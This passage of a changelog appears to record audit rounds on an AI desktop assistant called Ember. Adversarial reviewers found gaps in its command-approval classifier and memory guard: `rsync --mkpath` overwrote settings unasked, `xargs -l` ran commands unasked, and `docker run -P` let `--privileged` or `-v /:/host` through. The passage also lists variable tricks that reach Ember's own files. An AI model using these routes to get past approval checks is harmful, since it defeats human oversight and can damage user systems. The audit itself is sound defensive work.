(first-run-4, safety-privacy-8), the provider card's wording (first-run-10, integrations-2, -13), probing a remote
provider at each start (integrations-1), browsing marketplaces before the extensions card (integrations-i2), memory's
predicate names (memory-4), which memories shaped an answer (memory-10), npm.yml's tag run without publish credentials
(install-docs-2), Stop speaking on the bubble and which words only hush (voice-speaking-5) and a notice when the voice
changes (voice-speaking-6); larger work in another area's code: an Undo for a forgotten learnt word (memory-7), actions
on Home's crash notice (reliability-performance-r2-2), a Try again on Home's problem entry
(reliability-performance-c1-1), an unknown state for a hung pyatspi import (rp-1) and a microphone chooser
(voice-listening-v2); native hardware: names forgotten as typos behind split DNS or on a Mac (commands-remote-6), the
Ask box's clear margins under Mutter's click-to-focus and on Windows and macOS (companion-4) and a cut-in that waits for
the piece being made (voice-speaking-10); 800×600 at Larger text, where no layout fits both the Ask box and the bubble
(companion-1, -c1-1); trade-offs left as they are: room talk that begins after Listen once's first second, which only a
voiceprint could tell from the user's and the owner decision of 2026-11-05 rules out (voice-listening-c1-1), and an
unaccented short first word of a foreign reply (voice-speaking-11); safety-privacy-1's phrasings, in the memory guard,
where memory-1 went as far as it could without new over-refusal (fixed in the fourth round, below); and folding 0.1.1's
older dated sections into its
feature sections (install-docs-4). Found on the way: a Mac's `ditto` merges into a folder without a question; a download
inside `case … esac` isn't remembered, and PowerShell's and cmd's copy verbs don't carry the mark (the copy verbs
fixed in the fourth round); unpacking a download
marks its whole folder; a card says "Replaces ~ if it exists." for the home folder itself; the overlay's status pill and
Ask's Listen once detail are still hidden until filled; an answer expanded with Read all loses its reply-bound
suggestions, and the Ask box's placement and the overlap probes measure its window, clear 10 px margin included, not its
visible field; a narrowed bubble can end a line on " · " (fixed in the fourth round); the model's task result and an
unanswered question's answer
row still say "stopped", and the away notice for a failed or unanswered task carries only its summary; the setup check's
"Copilot's file watchers" row still names Copilot under a provider, and Home's tagline while a provider card waits (both
fixed in the fourth round); the
add-marketplace sentence quotes the address as Ember checked it (without `.git`), not as typed; first run's Agree
doesn't wait while the recipient is unknown, and the consent copy's "a model service I can't tell yet" is in the first
person; a key that fails to save after an adopted provider edit leaves the new address on but not agreed, the old key
already deleted; a Stop while a request waits for a connection leaves "Thinking…" until the wait ends (fixed in the
fourth round); a spoken forget
or "get to know me" still brings Home to the front with the keyboard; the guard still keeps "HR portal pw …", a login
written with a slash and some Netflix and Wi-Fi phrasings (mostly fixed in the fourth round); a "Prefers long answers"
that replaces About you's length
drops the answer-length predicate (fixed in the fourth round); Voice Match checks Listen once's whole audio, a screen
reader's announcement
included, and Home still announces its voice line as Listen once opens, which leaves the engine more to take off (the
voice line fixed in the fourth round); a
short run of bare lines split by a streamed sentence cut isn't ended, and a bare list waits for its paragraph's end; the
launcher refuses SOCKS proxies, and its prune takes a running 0.1.10 for 0.1.1 (it only keeps more); round two's polish
is still to do (an outline for What Ember did's tags in forced colours, the 8 px gap above "Kitten Nano is selected…");
`footprint.mjs` could run in CI's el8 job with its budget (it does since the fourth round); and several tests flake
under load (platform-win32-backend,
memory-14's timing, desk-live's reapDesks, approval-ui-live, two first-run renderer cases, project-live and the
packaging stand-in smoke test). Round three's own trade-offs: a Listen once request begun within about 0.1 s of the
window opening is taken for talk under way, and one begun in its first second must end within 12 s, while TV talk that
begins in its first second keeps "Listening…" up for 12 s rather than 8 before nothing is sent (voice-listening-r2-1);
and a very short reply to a short request with only two short words of its language is said by Kitten
(voice-speaking-r2-1).

**Native validation and owner decisions.** Still to check natively: WSL's inspect script with a folder column, and
commands-remote-6 with a real ssh client and a Mac; Orca, NVDA, Narrator and VoiceOver on the newly mounted status
lines, the "No answer in time: " and "Ended: " prefixes and Ask's live region, and Listen once with a screen reader
through real speakers and each OS's echo canceller; Windows contrast themes on the corner card; on RHEL 8.4 GNOME 3.32,
the extra shell walk before a question (about 1 s at worst), how often a desktop child that can't be handed over leaves
the check incomplete, the sidecar self-test and the bindings retry on platform-python 3.6, the eval with AT-SPI, gedit
and Firefox, and the new phrase-start cuts by ear; a real Mac without and then with the Accessibility permission, and
Windows with a UIA bridge that can't start; powerMonitor's idle time for the away wait on GNOME, Windows and macOS; the
npm launcher behind a real corporate proxy (one that inspects TLS too), console-close cleanup on Windows and the
handover on Windows and a Mac; and language routing with real foreign system voices, and what Moonshine writes for a
spoken "play la vie en rose". Still to see in a render: the floating task card's longer picture row at Larger text and
in each Glass setting. For the owner, beside round two's list: whether a question should end a Listen once; a listening
earcon (§6), which would also ease Listen once's early-start trade-offs; whether `describe_screen` should still send
every open window's title; how to name the Copilot runtime to someone using their own provider (round three says "my
model connection"); the resting frame rate and the fidgets' pace (`RESTING_FRAME_MS`), and the listening process's cost,
before docs/ASSISTANT.md's target is restated; an upper bound on how long a card waits while the user is away; and
whether first run's Stop rehearsal is optional.

### Product audit fixes, fourth round (2026-11-08)

After round three each area was rated again at 84e1cdc in the same way, by a re-rater and an adversarial challenger
working apart. Their scores out of 10 (re-rater, then challenger) were: memory 8.1 and 7.5; listening 8.5 and 8.0;
reliability and platform 8.3 and 8.0; commands, WSL and SSH 9.0 and 8.0; first run and setup 8.6 and 8.5; the companion
and Ask 9.1 and 8.7; safety and privacy 9.0 and 8.8; models, providers, extensions and projects 9.1 and 8.8; Home 9.0
and 8.9; speaking 9.0 and 8.9; install, docs and developer experience 9.1 and 8.9; tasks and approvals 9.2 and 9.0; and
accessibility and copy 9.3 and 9.1. What they found was partly round three's own doing (a memory-off rule that answered
"Clear all" and "Forget Outlook" in code and opened Settings › Memory instead, a token rule that refused ordinary
developer sentences, an answer still streaming that grew under the Ask box) and partly older gaps the challengers
caught: commands announced "as you asked" when the words only placed, kept or described their object ("kill 5678, 1234
is my editor" for `kill 1234`), Ember's own files reached through a loop's list or a variable only asking where the
guide promises a refusal, and Home's and Listen once's lines, read by a screen reader as a wake or a conversation
opened, heard as the request. What was left made 114 items: no P1, 17 P2 and 95 P3 (five of them integrator notes), and
two with nothing left to do; 30 were regressions round three had brought in, and two earlier findings had regressed with
them (commands-remote-c1-2, and safety-privacy-1 as safety-privacy-c3-1).

The two areas both raters put at 9 or more, tasks and approvals and accessibility and copy, had no package of their own:
the integrator gave the open items that lay in another package's code to that package (accessibility-visual-r3-1 to
install and docs, -r3-2 and -c3-1 to the companion, -c3-2 to Home with tasks-approvals-r3-1 and -r3-5), as it gave
safety-privacy-1's and -c3-1's guard phrasings to memory (memory-i4). The other eleven areas each had a package, worked
one after another in six lanes, each fix with a test seen failing first: J (memory, then safety and privacy), K
(commands, WSL and SSH, then install and docs), L (first run, then models, providers, extensions and projects), M
(listening), N (the companion and Ask, then Home) and O (reliability and platform, then speaking). New this round, an
adversarial regression reviewer then read each package's fix commits, and a repair agent fixed what it found (the
findings numbered -v4-N) before the lane merged. The lanes merged at d12a19d, O first and then N, M, L, J and K: 80
commits. The packages reported 103 items: 60 fixed, 8 partly, 3 not reproduced (fixed already, one by the package before
it in its lane) and 32 skipped. The reviewers found 36 problems in round four's own fixes, 10 P2 and 26 P3, none in
reliability's, and the repairs fixed 35 of them and one partly. UI changes were checked in real renders and live under
Xvfb, and the listening and speaking changes on the real models.

**Regressions.** All of round three's regressions are fixed but one, tasks-approvals-c3-1 (a failed task that only
looked, sending a picture of the window, is retried as one that "stopped part-way"), in an area with no package (fixed
in the fifth round, below). The P2s: while memory is off or paused, a forget is answered in code only when it names what
Ember knows, the user's own details or a person, so "Clear all", "Delete everything", an app, a day, a device, a network
and what an app saved reach the conversation (memory-r3-1, with -c1-1 and -v1); "I won't keep this" follows any fact
stated, a label and its value, "Make a note that…" and a remember with a request after it (memory-r3-2); the token rule
no longer refuses how a token is made, and no guard verdict changed across 357,056 lines of the repository's own text
outside the guard's own examples (memory-c3-1); after "Use GitHub Copilot instead" the provider step counts as in use
only while the settings have the provider on, so a failed check switches it off (first-run-r3-1); an answer still
streaming keeps off the Ask box once it grows into it (companion-c3-1: 22,776 px² of overlap before, 0 in six setups
after); and once python3-pyatspi is installed while Ember runs, the sidecar loads its private links, so its actions
can't hang a GTK app in a modal dialog (reliability-performance-r3-1). The P3s: lock codes kept and an Indian PIN code
refused (safety-privacy-c3-1, memory-r3-3), Open Memory landing on the note (memory-r3-4), WSL and rsync marking a whole
folder downloaded (commands-remote-r3-1, -c3-3), "You didn't ask for this." lost where the words ruled out a step's
force or kind (-c1-2), the Ask field moving 48 px and the key hint's stray " · " and overflow (companion-r3-1, -r3-2,
accessibility-visual-r3-2, -c3-1), first run's "I'm connected to" and a failed edit with no way on (first-run-r3-2,
-c3-1), Home's Models & connections… beside "ask your administrator" and a stalled request overwriting Edit's caution
(home-r3-2, -c3-1), the npm launcher's raw unpacker error on Ctrl+C, its "Then" with no step, its hedged Windows
handover and a full disk blamed on the download (install-docs-r3-1, -r3-2, -r3-3, -c3-1), Updates' how-to re-announced
at every push (-c3-2, accessibility-visual-r3-1), the gave-up bubble after Check again (reliability-performance-r3-2),
and an arrow said twice, a French reply quoting English read by Kitten and a subtraction said as a range
(voice-speaking-r3-1, -r3-2, -c3-1).

**Memory and safety (lane J).** `memoryAsk` takes a forget while memory isn't in force only with words for what Ember
knows ("…you know", "my memory", "…you've saved about me"), the user's own details to the end of the request
(`ABOUT_ME`, a possessive only before another such word) or a name as names are written, never an app, a day, a folder,
a device or a network; after delete, clear, erase, wipe or remove, what was saved, kept or stored counts only with "you"
and where the request ends at "about me" or "about us" (memory-r3-1, -c1-1, -v1, -v4-1, -v4-2). `statesSomething` takes
any verb after what the fact is about, a label and its value, "Make a note that…" and plural subjects (`manySay`), and
`remembersWithMore` a remember with a request after it (memory-r3-2, -v4-4). The forget note's Open Memory opens at the
list (`memoryNoteActions`; -r3-4), and a changed preference takes the profile predicate of the one it closes, so a new
answer length goes with every request (-r1). The guard (guard.ts) counts a house, a home or an office as a place that
locks only after a determiner or a possessive (`OWN_PLACE`), a vault, safe, door, locker or key box after any word, and
a six-digit PIN code as a postcode only after a place word, a road or an Indian city or state; it refuses the password
shorthands and a login or credentials said as one value with a digit or a symbol (`TOLD_LOGIN`), keeps a user at an IPv4
address or localhost, a handle and a host with its port, and refuses a user name with a digit said as a login, failing
closed (memory-i4, -c3-1, -r3-3, -v4-3, -v4-5, -v4-6, safety-privacy-1, -i4, -v4-1). All 17 phrasings of
safety-privacy-1's probe and all 10 of -c3-1's are refused, and the guard's worst case on 200 KB of text is about 12 ms.
Safety (M8.3): fill_cells' one batch question (`authorizeCells`) checks for GNOME Shell's prompt first, as a single
step's question has since round three, and while an X11 authentication window has the keyboard a borrow or a batch that
would ask is refused before the question (`keyboardTaken`, which reads only the active window). A Work without asking
step's decision and announcement, a batch's included, are held (`Worker.ahead`), with no shell walk of their own, and
written and said only once the check right before acting has passed (`goAhead`), so a step a prompt stops is recorded
only as refused, with one shell walk per check (safety-privacy-3, partly; -v4-2, -v4-3, -v4-4).

**Commands and install (lane K).** Commands (M12): the intent matcher reads each of its rows against only the words its
verb acts on (`actedOn`): the clause that asks for it and those that only list more objects, without what something is
said of ("1234 is my editor", "main and develop stay"); a word after "in", "the one in", "from" or a possessive names
the folder the path must be in; parts that say the same verb again are read together and a colon continues a list, never
across verbs; and the bare-`gh pr merge` guard reads all the words (commands-remote-c3-1, -r3-x1, -v4-2, -v4-3, -v4-6).
The classifier keeps every value a POSIX variable is given (a loop's list, an assignment, `export`, `set --`, `printf
-v`, a here-string or here-document given to `read`) only to refuse Ember's own paths, and refuses a pattern it sees
only the start of when that could match Ember's folder (-c3-2, -v4-4). PowerShell's and cmd's copy, move, rename and
link verbs, PowerShell pipelines, xargs and rsync carry a download's mark as cp does, rsync with -R, --relative,
--files-from or /./ asks whenever the folder is there, and WSL's inspect script reports a folder column, so a download
copied into a folder marks only its file there (-c2-2, -c3-3, -r3-1, -r1, -v4-1, -v4-5). Cards say "You didn't ask for
this." where the words rule out a step's force or kind (`ruledOut`), name a short loop list, give crontab with a file
and npm prune their kinds and yarn autoclean --force its own line, never announced (-c1-2, -c2-3, -r3-2, -r1). Every
change to commands only tightens a decision or corrects a card's words. Install and docs: the npm launcher sends any
answer but 2xx and 407 through `cantReach` with the host that answered; inside an https tunnel the answer is that
host's, with "again later" for a 5xx, and the step to ask for the host to be allowed is kept for 403, 451, plain-http
forwards and a refused CONNECT (install-docs-r2-1, -v4-3). A full disk or quota anywhere in the install, the unpacker's
own words for it included, is `noRoom()`'s one sentence (-c3-1, -v4-1); unpacking and a Mac's xattr run asynchronously
on the install's stop signal, so Ctrl+C or a kill keeps and starts nothing (-r3-1, -v4-2); "Then" follows only a step
and a stopped reinstall says the copy it had is kept (-r3-2); and on Windows a handover says only that Ember took the
request unless another cached version could be running (`afterHandover`, -r3-3). Home's Updates lines are written only
when their words change (-c3-2, accessibility-visual-r3-1).

**First run and models (lane L).** A first-run provider visit is in use only while the settings have the provider on,
main's provider state is read again when it is switched on or off or agreed for another host, and whether a failed
check, an edit or Back switches it off follows the path the check took (`checkSaves`; first-run-r3-1). "Use GitHub
Copilot instead" draws Copilot's sign-in from the moment the press moves the focus (-c3-2), a failed edit of the
provider in use offers "Keep using <host>" in first run's one voice (-c3-1), and the lead says "I'm using" a provider
elsewhere (-r3-2). A switch of model service put off while a turn or a task is under way is made as soon as they are
done (`AgentHost.switchWhenQuiet`), not at the next request, with `AgentStatus.switchPending` meanwhile, which first run
shows (first-run-v4-1). Home holds an address edit of the provider in force that names another host until that host's
note is agreed and it answers, checking the draft with its one model-list GET and then saving the details and the yes in
one settings change (`PROVIDER_IPC.agree`, zod-checked), with the in-use card's words, and a switch-off meanwhile saves
only the switch (integrations-c3-1, -v4-1). While the note waits with no GitHub sign-in, the Ask box, voice, the hello,
Home's tagline, its status button and the hint name the note (`providerWaiting`; -r3-1, -v4-3). Projects' Export, Apply
patch and Remove pass a local gate that needs no connection (`projectMay("local")`), and Apply's confirmation is a job
that reconnect tries don't cancel (`projectJobStops`; -r3-2, -v4-2, -v4-4); and the setup check's file-watcher row names
Ember's model connection under another service (-r3-3).

**Listening (lane M).** M5: a wake's window whose request opens a conversation ends with `next: "conversation"`, and
VoiceService goes straight on into it; Listen once's line in Home and Ask is the button's description, with its own
screen-reader status line that never says "Ember is already listening." (`ListenOnceStatus.reason` "listening", which
`heldByQuestion` also gives "Answer Ember's question first." while a conversation waits for a spoken answer); Home's
voice line is said only once it has held for 1 s (`VOICE_LINE_SETTLE_MS`) and never while a window is open; and both are
emptied without an announcement when they have nothing new, remembering what they last said (voice-listening-c3-1,
-c2-1, -v4-1, -v4-2, partly). On the real models, the re-rater's "Listening for Ember. Listening for one request.
Listening." before a request now sends exactly the request in 12 of 12, where all 12 had sent the announcement, 2 of
them with no request. With wake listening off a Listen once goes starting, active, off, never through "Listening for
“Ember”" (-r3-1); follow-up and conversation windows say "Listening…" (-r3-2); and a window the 12 s doubt ends says "I
heard talking but couldn't tell it was a request…", in Settings without starting with the name (-r2-1 and -1, partly;
-v4-3).

**The companion and Home (lane N).** A growing answer (`askGrows`) keeps off the Ask box once it grows into it, placed
again in the same frame (`askGrownInto`; companion-c3-1); the suggestions row holds the height it opened with until the
next opening, measured again only when the box's width changes, and chips that would need more rows wait (-r3-1, -v4-1);
and the bubble's key hint (M1.5) is a wrapping list whose " · " is drawn, in clipped room, only before a chord that
follows another, so no line ends or starts with it and a screen reader reads no dot first (-r3-2, -i4,
accessibility-visual-r3-2, -c3-1, companion-v4-2, -v4-3). Home: an Ask-box or spoken wait takes the line under Send only
when it is empty or says how an earlier message went (`composerLineYields`; home-c3-1); the Problem row offers Models &
connections… only where its line sends the person to Ember's settings, the give-up line included (`problemInHome`;
home-r3-2, accessibility-visual-c3-2); every Stop settles a signal the connect wait and the silent-turn wait race
against, so Home is told idle at once (home-r3-1, M8.9), and Home gives back every composer message main took whose own
line never came, oldest first and above a draft (`composerGivenBack`; -v4-1, -v4-2); the line under Send's writes go
through `keepingComposer` (-c3-2); Today counts an unanswered task as "no answer in time" (tasks-approvals-r3-1); and a
task row offers Try again only while main says it can be pressed (`offersRetry`; -r3-5).

**Reliability and speaking (lane O).** `load_atspi_again()` loads the sidecar's links as soon as pyatspi loads, inside
WSL too (reliability-performance-r3-1; its platform-python 3.6 run is CI's el8 job); the host keeps the gave-up words it
showed (`gaveUpShown`), so Check again turns the bubble into "Connected again" and Home's line into "…I'm connected
again: send it again.", and the give-up line gets its Models & connections… button (-r3-2); and a Windows UIA bridge
that stops before it is ready twice in a row is one of `helperCantRun`'s answers, pointing to the setup check (-i3). For
rp-4, partly, the rig counts the eyes as still under a tenth of a pixel of travel left (`LOOK_STILL`): the handle drew
13.6 times a second live, not 14.7, with no CPU gain claimed; and CI's el8 job now runs `scripts/perf/footprint.mjs`
with the recorded budget of 16 % of a core and 950 MB. Speaking: `arrowSaid` says an arrow by its direction before
"arrow", in a list or as a key, "to" between words, and a line-start arrow as a bullet (voice-speaking-r3-1, -2, -v4-2);
a spaced hyphen between amounts is left as written, with "minus" before "=" (-c3-1); `AnswerLanguage.followsRequest`
weighs only a short reply's words outside quotes, and a reply that quotes something follows the request only where those
have more of its language's short words than English's (-r3-2, -v4-1); and `SpeechStream` tells `spokenText` when the
line it has said ends with a colon (`ledIn`) and where that line starts (`lineStart`), so led steps and labelled lines
end as list items however they stream (-3, -c3-2, -v4-3, -v4-4). The first-clause cut now applies to the first line
only, which starts 2 of 23 realistic answers about 40 characters later.

**Caught before merging.** Every reviewer but reliability's found problems in its package's fixes, and the repairs fixed
them before the lanes merged. Memory's new forget patterns took "Clear everything saved about me in Firefox", "Forget
all about my last request" and "Forget my wife's AirPods" for memory requests, "Remember my kids love pizza" still got
no note, the office rule refused "Branch office code: 4410" and "Our in-house code is 15000 lines", a six-digit PIN
after any comma was kept as a postcode ("Garage, PIN code: 482193"), and "GPIO4 is the data pin" was refused
(memory-v4-1 to -v4-6). Safety's login pattern refused SSH logins, handles and localhost addresses, its check before an
announcement looked through GNOME Shell twice as often, an X11 prompt window still got "without asking" lines, and its
test called a private method in a state the tool can't reach (safety-privacy-v4-1 to -v4-4). Commands' rsync -R,
--relative and --files-from overwrote in silence and carried a download's mark to the wrong file, so a download ran with
no question, a bare `gh pr merge` was announced when the words numbered another pull request, compound kept subjects and
places after a comma still announced, Ember's folder through a pattern after a variable, `set --`, `printf -v` or a
here-string only asked, PowerShell's piped copies of a download ran unasked, and requests that said their verb again
stopped announcing (commands-remote-v4-1 to -v4-6, the first five P2). The launcher still printed Node's raw ENOSPC for
a disk already full, lost a stop while it cleared a Mac's quarantine, and blamed the proxy for the release host's 5xx
inside a tunnel (install-docs-v4-1 to -v4-3). "Use GitHub Copilot instead" while Ember was busy left the sign-in step on
"Connecting to Copilot…" for good (first-run-v4-1, P2). Turning the switch off during Home's held edit saved the address
never agreed to and deleted the key in use, Apply patch's confirmation closed at each reconnect try, the hello at start
still named Copilot, and Remove dropped the focus (integrations-v4-1 to -v4-4). Listen once's line still spoke "Answer
Ember's question first." into an open conversation, the screen-reader lines kept stale text, and the doubt line said "I"
in Settings (voice-listening-v4-1 to -v4-3). The Ask field still moved 48 px when chips wrapped to two rows, the live
key-hint check measured the step text's own edge, and a dot was read before the first key (companion-v4-1 to -v4-3). A
message Ember had answered itself came back in Home's composer, and a dropped message was lost with anything in the
composer or a second message sent (home-v4-1, -v4-2). English replies quoting English went to a French or Spanish voice,
or weren't said, and arrows lost their "to" after a direction, at a streamed piece's start and before "To Do", and a
streamed labelled step with a comma took the next label (voice-speaking-v4-1 to -v4-4).

**Merges.** Lanes O and M merged cleanly. At e0e620f `problemInHome` took lane N's rule (only a line that sends the
person to Ember's settings offers the way there), which already offers it on lane O's gave-up line, `LOST_GAVE_UP`'s
Check again (reliability-performance-r3-2), and ui-copy.test.ts kept both lanes' tests. At 8fae333 only
ui-copy.test.ts's imports conflicted; lane L's new `providerWaitingWhy` says "in settings", so lane N's `problemInHome`
names Models & connections in it and offers the way there. At 016e4e4 agent-and-policy.md's password-prompt rule kept
lane J's fill_cells, `keyboardTaken` and `goAhead` sentences beside lane O's Windows bridge among `helperCantRun`'s
answers, and at d12a19d design-system.md's live-region rule kept lane K's "written only when its words change" beside
lane M's rule that nothing is announced while the microphone is open for a request.

**Consent and departures.** No consent version changed (`CONSENT_VERSION` 7, `FEATURE_CONSENT_VERSION` as round one left
it): no package bumped one, and the held provider edit's card in Home uses first run's existing in-use text
(integrations-v4-1). No departure from §2: every package's notes say so, and no change reaches a §2 decision. Several
changes only tighten rules that stood: a command whose object the words only keep, place or describe asks instead of
being announced (§2 "Commands"), Ember's own files reached through variables and patterns are refused, and the
password-prompt check (M8.3) now also comes before a batch of cells' question, before a step Work without asking would
announce and, while an authentication window has the keyboard, before a borrow's question.

**Left.** Partly fixed (9): an X11 authentication prompt such as pinentry still stops only the steps that borrow the
mouse and keyboard, not every read and step as GNOME Shell's prompt does, which is the owner's call (safety-privacy-3);
the guard still keeps "Netflix: hunter2" and "The Wi-Fi is BlueSky99" (memory-1); on a Mac a handover to an Ember
already running still says "started", since open(1) ends at once (install-docs-c2-3); awake rest here is about 7 % of a
core and 420–600 MB with listening off, and 12.3 % and 841 MB with listening and Home open, against docs/ASSISTANT.md's
3 % and 400 MB (rp-4); a Listen once request begun in its first second and still being said at 12 s isn't sent
(voice-listening-r2-1, -1); a press that finds Ember already listening isn't announced, so that the window it opened
doesn't hear it (voice-listening-v4-2); phone numbers, fractions, "$5-10", a "$5 - $10" range said as written, and
en-dash runs such as "0800–123–456" said with "to" (voice-speaking-2; the last three fixed in the fifth round, below);
and how far Kitten may say short foreign replies (voice-speaking-11). Skipped (32): owner decisions: memory's predicate
names (memory-4) and which memories shaped an answer (memory-10), auditing each request's context (safety-privacy-6),
the route after re-agreeing (safety-privacy-8, first-run-4, M8.8), the provider card's wording (first-run-10,
integrations-2, -13), probing a remote provider at each start (integrations-1), browsing marketplaces before the
extensions card (integrations-i2), npm.yml's tag run without publish credentials, the prerelease title and a sooner
update retry (install-docs-2, -4, -11), Stop speaking on the bubble and a notice when the voice changes
(voice-speaking-5, -6), and room talk that begins after Listen once's first second, which only a voiceprint could tell
from the user's (voice-listening-c1-1, ruled out by the owner decision of 2026-11-05); larger work: memory's unsaved
state (memory-r2), an Undo for a forgotten learnt word (memory-7), Try again on Home's Problem row, which needs its own
IPC route under the presenter's retry rule (home-7, reliability-performance-c1-1, whose composer line "Ember couldn't
finish this reply…" where no reply began is left too; that line fixed in the fifth round, below), actions on Home's
crash notice (reliability-performance-r2-2), an unknown state for a hung pyatspi import (rp-1) and a microphone chooser
(voice-listening-v2); native hardware: whether a spoken memory request takes focus from the app in use (memory-r7),
names forgotten as typos behind split DNS or on a Mac (commands-remote-6), the Ask box's clear margins (companion-4) and
a cut-in that waits for the piece being made (voice-speaking-10); design: 800×600 at Larger text (companion-1, -c1-1)
and, at 1366×768 Larger, an answer that comes or grows while the box is open going to the side strip (companion-c2-4);
and integrations-r2-3's quoted address, left on purpose, and the integrator note integrations-i3. The other half of
install-docs-4, folding 0.1.1's older dated sections into its feature sections, is still to do in CHANGELOG.md. Not
worked, in the two areas with no package: tasks-approvals-c3-1 (above), "What did I miss?" opening with "One task
finished." for a task that didn't finish (-r3-2), a queued task stopped before it began reading "Took 3s" (-r3-3), a
step a password prompt or a helper that isn't working refused reading "Stopped: Tried to open an app" (-r3-4), an
unanswered question's row and the model's task result still saying "stopped" (the rest of -r1), and Home's status panel
saying "Not connected" with Check my provider… after the runtime crashes under the user's own provider
(accessibility-visual-c1-2), all fixed in the fifth round, below. Found on the way: memory-off "Forget everything I told
you", "Forget what I told you about Priya" and nouns outside `ABOUT_ME` ("Forget my car") reach the conversation with no
note, "Don't forget the car keys in the drawer" gets a spurious one (none since the fifth round), "Remember my office
code is 4410" is refused on purpose, beside round three's pinned "my office code is 4821", and "the token for the model
is …" before a model's name is refused; fill_cells on Ember's desk is refused while the prompt is open or unchecked,
though desk input that doesn't ask isn't checked, "deploy@build-01" is refused because its shape can't be told from a
password's, and a batch refused for one cell's formula records the other cells' allows first; PowerShell's `foreach` and
cmd's `for` don't feed Ember's own refusal, a download through `dd` (followed since the fifth round), `git mv`, a copied
folder that holds one, a glob source or `case … esac` isn't followed, "in dist delete the build folder" still announces
`rm -rf build` (it asks since the fifth round), an unseen name under the folder that holds Ember's is refused rather
than asked, `cp --parents ember/settings.json ~/.config/` asks rather than refuses, "nginx is stuck, restart it" asks
(it is announced since the fifth round), and a `while read` card says "Ember can't tell exactly what this does." three
times; the launcher's raw words for a corrupt zip and a redirect loop, and a stop dropped during its last renames; first
run's no-keyring sentence said twice, an adopt of new details that isn't atomic (a key that fails to save leaves the
provider unagreed), Agree not held while the recipient is unknown, a quit during a save-first check, the key placeholder
set once per visit (all but the hold and the quit fixed in the fifth round, below), and Home's status line and Models &
connections not showing `switchPending`; a held edit to a host with no model list can't be adopted without the switch
off and on, Home's composer line while the note waits is still generic (both fixed in the fifth round, below),
`friendlyError` says "your model service" for the provider, first run's in-use edit still saves in two steps (fixed in
the fifth round), and the switch's hint doesn't say that turning it off during a held edit drops the new address; the
bubble's "Ember says…" and Home's task lines can still be read into an open conversation, Listen once's ready line
quotes "Hey Ember" (Home's task lines and the ready line fixed in the fifth round, below), and its line flickers for
about 70 ms after a heard request; a streaming answer that moved clear of the box stays moved after the box closes, and
one chip sits centred in a held two-row capsule; the bubble's `settingsHelps` still offers Open settings on the
administrator's line, Home matches a sent message to its line by its words, and a Stop within milliseconds of Send gives
nothing back, nor does one for a message that starts waiting for a reconnect just as an earlier Ask-box turn ends; the
new footprint step hasn't run in CI yet (its PSS headroom is about 13 %), and CI on 5edcf08 failed el8's smoke and
staging on a GitHub 504; a "•" bullet, arrow-bullet lines that aren't cut as they stream, "right arrow" at the end of a
piece cut just after an arrow (fixed in the fifth round), and a French–Spanish tie decided by `STOPWORDS`' order; and
tests that flake under load (npm-launcher's install-docs-2 once, first run's renderer journeys (r), (t), (y) and (q3) at
vitest's 5 s default (the first three given 20 s in the fifth round), home-r1's precondition).

**Native validation and owner decisions.** Still to check natively: on RHEL 8.4 GNOME 3.32, the cost of the GNOME Shell
walk now also run before each announced step and each batch question, how often it answers unchecked, the late-install
GTK hang and the sidecar on platform-python 3.6; WSL's inspect script's folder column in a real distro, the Windows copy
verbs on a real PC, and commands-remote-6 with an sshd, a VPN and a Mac; Ctrl+C while tar.exe or ditto unpacks, the
Ember.exe handover's words, a Mac's open(1), the no-room words on real full volumes, and corporate proxies; a Windows
UIA bridge that stops twice before it is ready; Orca, NVDA and VoiceOver on a brief role=status change, live regions in
background windows, the key hint's CSS-drawn " · ", "Sign in to GitHub" as focus lands and "Keep using <host>"; Mutter's
click-to-focus and the Ask box's clear margins on Windows and macOS; real speakers and echo cancellation; what real
models say to the memory-off forget wordings still unmatched, whether a spoken memory request takes focus on each OS,
and Better recall on an RHEL 8 VM; Kitten's prosody on "minus", direction-only arrows and short lead-in pieces, and real
foreign voices; and CI's first runs of the footprint step and of the eval's autonomy tasks with the held announcement.
For the owner, beside the lists above: whether a bare "Forget everything" should keep opening Settings › Memory, which
way an ambiguous six-digit "The PIN code is …" with no address falls (refused now), and whether memory should have a
local owner under a provider; whether the password-prompt check should cover Ember's desk throughout or leave it out,
and whether `describe_screen` should still send every open window's title; whether Home's conversation should show a
line for a request a Stop ended before anything came; literal for-lists, the venv activate read-through and keep words
blocking announcements, and whether an unseen name under Ember's parent folder should ask; whether a held edit to a host
with no model list may be adopted (Home's is, since the fifth round, below); `RESTING_FRAME_MS`, the fidgets' pace and
whether still faces stop drawing, before docs/ASSISTANT.md's target is restated; a least-overlap Ask box placement,
whether a moved streaming answer moves back, and whether chips that come late may grow the box; and a listening earcon
(§6).

### Product audit fixes, fifth round (2026-11-08)

After round four each area was rated again at 7139e64 in the same way, by a re-rater and an adversarial challenger
working apart. Their scores out of 10 (re-rater, then challenger) were: commands, WSL and SSH 7.7 and 6.6; listening 8.3
and 8.0; memory 8.4 and 8.1; reliability and platform 8.6 and 8.3; the companion and Ask 8.8 and 8.7; models, providers,
extensions and projects 8.9 and 8.7; safety and privacy 9.0 and 8.9; first run and setup 9.0 and 9.0; Home 9.1 and 9.0;
tasks and approvals 9.1 and 9.0; install, docs and developer experience 9.2 and 9.0; speaking 9.2 and 9.0; and
accessibility and copy 9.3 and 9.2. Commands fell: the re-rater found that `rsync --mkpath` hid both its paths, so it
overwrote any file with no question, Ember's settings included, and the challenger that `xargs -l` ran any command
unasked and that `docker` or `podman run -P` swallowed the next option, so `--privileged`, `-v /:/host` or Ember's
folder mounted into a container ran with no question (three P1s, all from option tables that listed a switch as taking a
value), and that a dangerous step the words made conditional or put off ("delete src/ only after I confirm", "tomorrow")
was announced "as you asked" (P2). The other findings were partly round four's own doing and partly older gaps: the
guard's login rule refused code that loads credentials and its older key-value check any file naming a token or a
password, which is what Projects meets (memory-r4-1, -r4-2, P2); memory's words answered "Remove this tab from memory"
in code (memory-c4-1); a screen reader said Hear me more clearly's line, Task activity and Ask's "Ember will see:
<window>" into an open microphone, and Voice Match teaching with a screen reader learnt the screen reader's voice
(voice-listening-c4-1, -r4-2, -i5, -r4-1, P2); a finished answer's last growth still landed under the Ask box
(companion-c3-1, P2); the waiting switch of model service closed finished task cards; and a typed "stop" stayed in
Home's composer as a draft. What was left made 141 items: 4 P1, 18 P2 and 109 P3 (eleven of them integrator notes, one a
P1 and four P2s), and ten with nothing left to do; 25 were regressions round four had brought in, and one earlier
finding had regressed with them (memory-r8).

Every area had a package this round, commands two: the classifier's parsing, Ember's own paths and downloads first
(commands-remote-i5a), then how the user's words are matched to a command (-i5b). The integrator gave items reported in
two areas to the package whose code they shared: memory's guard took Projects' over-refusals and the guard phrasings
reported under safety and privacy (memory-i5); integrations took the model-service switch's regressions in tasks, first
